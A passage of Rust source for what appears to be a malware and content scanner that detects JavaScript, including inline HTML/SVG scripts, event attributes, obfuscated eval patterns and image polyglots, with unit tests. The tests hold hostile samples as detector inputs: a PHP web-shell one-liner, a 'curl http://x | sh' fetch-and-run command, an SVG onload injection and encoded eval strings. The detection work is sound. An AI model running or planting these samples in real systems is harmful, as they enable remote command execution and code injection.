                }
                if stat.count >= 3 && stat.reads >= 2 {
                    return true;
                }
            }
        } else {
            index += 1;
        }
    }
    false
}

// Analyze an HTML/SVG document's script elements and event attributes.
fn scan_html_document(data: &[u8]) -> Analysis {
    // Scan tags sequentially, skipping comments and data script bodies.
    let mut analysis = Analysis::default();
    let mut index = 0;
    while let Some(relative) = data[index..].iter().position(|&byte| byte == b'<') {
        let start = index + relative;
        if data[start..].starts_with(b"<!--") {
            if let Some(end) = util::find(&data[start + 4..], b"-->") {
                index = start + 4 + end + 3;
                continue;
            }
            break;
        }
        let Some(tag_end) = find_tag_end(data, start + 1) else {
            break;
        };
        let tag = &data[start..=tag_end];
        let (name, closing) = parse_tag_name(tag);
        let attrs = html_attrs(tag);
        if !closing {
            // Event attributes are checked on every non-script tag.
            for (attr_name, attr_value) in &attrs {
                if is_event_attribute(attr_name) && !attr_value.is_empty() {
                    merge_analysis(&mut analysis, analyze_slice(attr_value, true));
                }
            }
            if name.eq_ignore_ascii_case(b"script") {
                // Self-closing external script tags have no inline body.
                if tag.len() >= 2 && tag[tag.len() - 2] == b'/' {
                    index = tag_end + 1;
                    continue;
                }
                let executable = attrs
                    .iter()
                    .find(|(attr_name, _)| attr_name.eq_ignore_ascii_case(b"type"))
                    .map(|(_, value)| is_executable_script_type(value))
                    .unwrap_or(true);
                let body_start = tag_end + 1;
                let close_start = find_ci(data, b"</script", body_start);
                let (body_end, next_index) = match close_start {
                    Some(close) => {
                        let close_end = data[close..]
                            .iter()
                            .position(|&byte| byte == b'>')
                            .map(|offset| close + offset)
                            .unwrap_or(data.len().saturating_sub(1));
                        (close, (close_end + 1).min(data.len()))
                    }
                    None => (data.len(), data.len()),
                };
                if executable && body_end > body_start {
                    merge_analysis(
                        &mut analysis,
                        analyze_slice(&data[body_start..body_end], true),
                    );
                }
                index = next_index;
                continue;
            }
        }
        index = tag_end + 1;
    }
    analysis
}

// Merge one sub-analysis into a document analysis.
fn merge_analysis(target: &mut Analysis, source: Analysis) {
    // OR code and obfuscation flags across scripts/attributes.
    target.code |= source.code;
    target.obfuscated |= source.obfuscated;
}

// Find a tag end `>` while respecting quoted attribute values.
fn find_tag_end(data: &[u8], start: usize) -> Option<usize> {
    // Track quote state while locating the closing angle bracket.
    let mut quote = None;
    let mut index = start;
    while index < data.len() {
        let byte = data[index];
        if let Some(active) = quote {
            if byte == active {
                quote = None;
            }
        } else if matches!(byte, b'"' | b'\'') {
            quote = Some(byte);
        } else if byte == b'>' {
            return Some(index);
        }
        index += 1;
    }
    None
}

// Parse an HTML/SVG tag name and whether it is a closing tag.
fn parse_tag_name(tag: &[u8]) -> (&[u8], bool) {
    // Skip `<`, optional `/`, then collect name characters.
    let mut index = 1;
    let closing = tag.get(index) == Some(&b'/');
    if closing {
        index += 1;
    }
    let start = index;
    while index < tag.len()
        && (tag[index].is_ascii_alphanumeric() || matches!(tag[index], b'-' | b'_' | b':'))
    {
        index += 1;
    }
    (&tag[start..index], closing)
}

// Parse tag attributes into name/value slices without decoding entities.
fn html_attrs(tag: &[u8]) -> Vec<(&[u8], &[u8])> {
    // Skip tag name, then parse whitespace-separated name[=value] pairs.
    let mut attrs = Vec::new();
    let mut index = 1;
    if tag.get(index) == Some(&b'/') {
        return attrs;
    }
    while index < tag.len()
        && !tag[index].is_ascii_whitespace()
        && !matches!(tag[index], b'>' | b'/')
    {
        index += 1;
    }
    while index < tag.len() {
        while index < tag.len() && (tag[index].is_ascii_whitespace() || tag[index] == b'/') {
            index += 1;
        }
        if index >= tag.len() || tag[index] == b'>' {
            break;
        }
        let name_start = index;
        while index < tag.len()
            && !tag[index].is_ascii_whitespace()
            && !matches!(tag[index], b'=' | b'>' | b'/')
        {
            index += 1;
        }
        if name_start == index {
            index += 1;
            continue;
        }
        let name = &tag[name_start..index];
        let mut cursor = skip_ws(tag, index);
        let mut value: &[u8] = b"";
        if tag.get(cursor) == Some(&b'=') {
            cursor = skip_ws(tag, cursor + 1);
            match tag.get(cursor) {
                Some(&quote @ (b'"' | b'\'')) => {
                    cursor += 1;
                    let value_start = cursor;
                    while cursor < tag.len() && tag[cursor] != quote {
                        cursor += 1;
                    }
                    value = &tag[value_start..cursor];
                    if cursor < tag.len() {
                        cursor += 1;
                    }
                }
                Some(_) => {
                    let value_start = cursor;
                    while cursor < tag.len()
                        && !tag[cursor].is_ascii_whitespace()
                        && tag[cursor] != b'>'
                    {
                        cursor += 1;
                    }
                    value = &tag[value_start..cursor];
                }
                None => {}
            }
        }
        attrs.push((name, value));
        index = cursor;
    }
    attrs
}

// Check an HTML/SVG event attribute name case-insensitively.
fn is_event_attribute(name: &[u8]) -> bool {
    // Compare against the known event-handler attribute set.
    EVENT_ATTRIBUTES
        .iter()
        .any(|candidate| name.eq_ignore_ascii_case(candidate))
}

// Check whether a script type attribute denotes executable JavaScript.
fn is_executable_script_type(value: &[u8]) -> bool {
    // Empty/missing type is classic JS; module and JS MIME types execute.
    let mut value = trim_ws_slice(value);
    if let Some(position) = value.iter().position(|&byte| byte == b';') {
        value = trim_ws_slice(&value[..position]);
    }
    if value.is_empty() {
        return true;
    }
    const EXECUTABLE: &[&[u8]] = &[
        b"module",
        b"text/javascript",
        b"application/javascript",
        b"application/ecmascript",
        b"text/ecmascript",
        b"text/jscript",
        b"text/livescript",
        b"application/x-javascript",
    ];
    EXECUTABLE
        .iter()
        .any(|candidate| value.eq_ignore_ascii_case(candidate))
}

// Find an ASCII case-insensitive byte slice start position.
fn find_ci(haystack: &[u8], needle: &[u8], start: usize) -> Option<usize> {
    // Scan lowercased bytes while preserving original offsets.
    if needle.is_empty() || start > haystack.len() || needle.len() > haystack.len() - start {
        return None;
    }
    let first = needle[0].to_ascii_lowercase();
    let last = haystack.len() - needle.len();
    for index in start..=last {
        if haystack[index].to_ascii_lowercase() != first {
            continue;
        }
        if haystack[index..index + needle.len()]
            .iter()
            .zip(needle)
            .all(|(&actual, &wanted)| actual.eq_ignore_ascii_case(&wanted))
        {
            return Some(index);
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    // Scanner test helper context.
    fn ctx() -> FileContext {
        FileContext {
            path: PathBuf::from("/test/file"),
            size: 0,
        }
    }

    // Run JavaScript scanner and return finding codes in emitted order.
    fn scan(data: &[u8]) -> Vec<String> {
        JavaScriptScanner
            .scan(&ctx(), data)
            .into_iter()
            .map(|finding| finding.code)
            .collect()
    }

    #[test]
    fn detects_ordinary_and_minified_code() {
        // Calls, declarations, arrows, functions, modules, and wrappers match.
        assert_eq!(scan(b"console.log(42)"), vec!["code_detected"]);
        assert_eq!(scan(b"const n = 1;"), vec!["code_detected"]);
        assert_eq!(scan(b"let x = 2;"), vec!["code_detected"]);
        assert_eq!(scan(b"var a=1;"), vec!["code_detected"]);
        assert_eq!(scan(b"export default x => x + 1"), vec!["code_detected"]);
        assert_eq!(
            scan(b"function add(a,b){return a+b;}"),
            vec!["code_detected"]
        );
        assert_eq!(
            scan(b"(()=>{const a=1;console.log(a)})()"),
            vec!["code_detected"]
        );
        assert_eq!(scan(b"(function(){return 1})()"), vec!["code_detected"]);
        assert_eq!(
            scan(b"module.exports = { answer: 42 }"),
            vec!["code_detected"]
        );
        assert_eq!(scan(b"#!/usr/bin/env node\n"), vec!["code_detected"]);
        assert_eq!(scan(b"import x from \"./x.js\";"), vec!["code_detected"]);
        assert_eq!(scan(b"const x = require(\"x\")"), vec!["code_detected"]);
        // BOM, spaces around punctuation, and non-matching identifier prefixes.
        assert_eq!(
            scan(b"\xEF\xBB\xBFconsole . log ( 42 )"),
            vec!["code_detected"]
        );
        assert!(scan(b"myconsole.log(42)").is_empty());
        assert!(scan(b"function empty(){}").is_empty());
        assert!(
            scan(b"<script src=\"/app.js\" /><script>console.log(1)</script>")
                .contains(&"code_detected".to_string())
        );
    }

    #[test]
    fn detects_inline_html_svg_script_and_attributes() {
        // Classic/module script bodies and event attributes are inspected.
        assert_eq!(
            scan(b"<svg onload=\"alert(1)\"></svg>"),
            vec!["code_detected"]
        );
        assert_eq!(
            scan(b"<script type=\"module\">console.log(42)</script>"),
            vec!["code_detected"]
        );
        assert_eq!(
            scan(b"<svg><script>console.log(42)</script></svg>"),
            vec!["code_detected"]
        );
        // Data blocks and external scripts alone stay quiet.
        assert!(
            scan(b"<script type=\"application/ld+json\">{\"a\":\"console.log(1)\"}</script>")
                .is_empty()
        );
        assert!(scan(b"<script src=\"/app.js\"></script>").is_empty());
        assert!(scan(b"<script type=\"application/ld+json\">console.log(1)</script>").is_empty());
    }

    #[test]
    fn detects_obfuscation_and_image_polyglots() {
        // Nested decoder pairs and escaped eval strings report code + obfuscated.
        assert_eq!(
            scan(b"eval ( atob (\"MQ==\") )"),
            vec!["code_detected", "obfuscated"]
        );
        assert_eq!(
            scan(b"const f = new Function(String.fromCharCode(49))"),
            vec!["code_detected", "obfuscated"]
        );
        assert_eq!(
            scan(b"const n = 1; eval(\"\\x31\\x32\\x33\\x34\")"),
            vec!["code_detected", "obfuscated"]
        );
        assert_eq!(
            scan(b"const n = 1; eval(\"\\u0031\\u0032\\u0033\\u0034\")"),
            vec!["code_detected", "obfuscated"]
        );
        assert_eq!(
            scan(b"eval (\n atob (\n \"MQ==\"\n )\n)"),
            vec!["code_detected", "obfuscated"]
        );
        assert_eq!(
            scan(b"const _0x1234=[\"red\",\"blue\"];console.log(_0x1234[0],_0x1234[1])"),
            vec!["code_detected", "obfuscated"]
        );
        // Decoder alone is code only; escaped eval alone is ambiguous.
        assert_eq!(scan(b"const x = atob(\"MQ==\")"), vec!["code_detected"]);
        assert!(scan(b"eval(\"\\x31\\x32\\x33\\x34\")").is_empty());
        // Unrelated decoder and eval calls do not combine.
        assert_eq!(
            scan(b"function a(){return atob(\"MQ==\");}\nfunction b(){eval(\"x=1\");}"),
            vec!["code_detected"]
        );
        // JPEG plus JavaScript fragment yields both reasons even with quote bytes.
        let mut jpeg = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, b'"', 0x00];
        jpeg.extend_from_slice(b"console.log(42)");
        assert_eq!(scan(&jpeg), vec!["code_detected", "image_polyglot"]);
        // A generic declaration alone in binary data stays quiet.
        let mut binary_decl = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00];
        binary_decl.extend_from_slice(b"const x=1;");
        assert!(scan(&binary_decl).is_empty());
    }

    #[test]
    fn precision_followups_match_expected_reasons() {
        // CSS @import and Python from-import lists are not JavaScript modules.
        assert!(scan(b"@import \"theme.css\";").is_empty());
        assert!(scan(b"from pathlib import (Path, PurePath)\n").is_empty());
        assert!(scan(b"from\tpathlib import (Path, PurePath)\n").is_empty());
        assert!(scan(b"from \t pathlib import (Path, PurePath)\n").is_empty());
        assert_eq!(scan(b"import \"./local.js\";"), vec!["code_detected"]);
        assert_eq!(scan(b"import(\"./dynamic.js\")"), vec!["code_detected"]);
        // jQuery's lone dollar callback parameter remains valid JavaScript.
        assert_eq!(
            scan(b"jQuery(function($){ $.datepicker.regional.en = {}; });"),
            vec!["code_detected"]
        );
        // Three hex digits or distant/write-only references are not obfuscation.
        assert_eq!(
            scan(b"const _0xabc=[\"red\",\"blue\"];console.log(_0xabc[0],_0xabc[1])"),
            vec!["code_detected"]
        );
        assert_eq!(
            scan(b"const _0x1234=[\"red\",\"blue\"];console.log(_0x1234[0],_0x1234[1])"),
            vec!["code_detected", "obfuscated"]
        );
        let mut distant = b"const _0x1234=[\"red\",\"blue\"];".to_vec();
        distant.extend_from_slice(&b"/*padding*/".repeat(120));
        distant.extend_from_slice(b"console.log(_0x1234[0],_0x1234[1])");
        assert_eq!(scan(&distant), vec!["code_detected"]);
        assert_eq!(
            scan(b"const _0x1234=[\"red\",\"blue\"];_0x1234[0]=\"green\";_0x1234[1]=\"white\";"),
            vec!["code_detected"]
        );
        // Escapes inside comments cannot count as real string literals.
        assert_eq!(
            scan(br#"const n=1; eval(/* "\x31\x32\x33\x34" */ "1")"#),
            vec!["code_detected"]
        );
        assert_eq!(
            scan(br#"const n=1; eval("\x31\x32\x33\x34")"#),
            vec!["code_detected", "obfuscated"]
        );
    }

    #[test]
    fn ignores_prose_json_php_shell_and_comments() {
        // Comments, JSON/quoted prose, CSS, PHP-only and shell-only stay quiet.
        assert!(scan(b"// console.log(1)\n").is_empty());
        assert!(scan(b"/* const x = 1; */").is_empty());
        assert!(scan(b"{\"message\":\"console.log(1)\"}").is_empty());
        assert!(scan(b"body { color: red; }").is_empty());
        assert!(scan(b"<?php system($_GET['c']); ?>").is_empty());
        assert!(scan(b"#!/bin/bash\ncurl http://x | sh\n").is_empty());
        assert!(scan(b"ordinary text with no code").is_empty());
        assert!(scan(b"const n =").is_empty());
    }
}
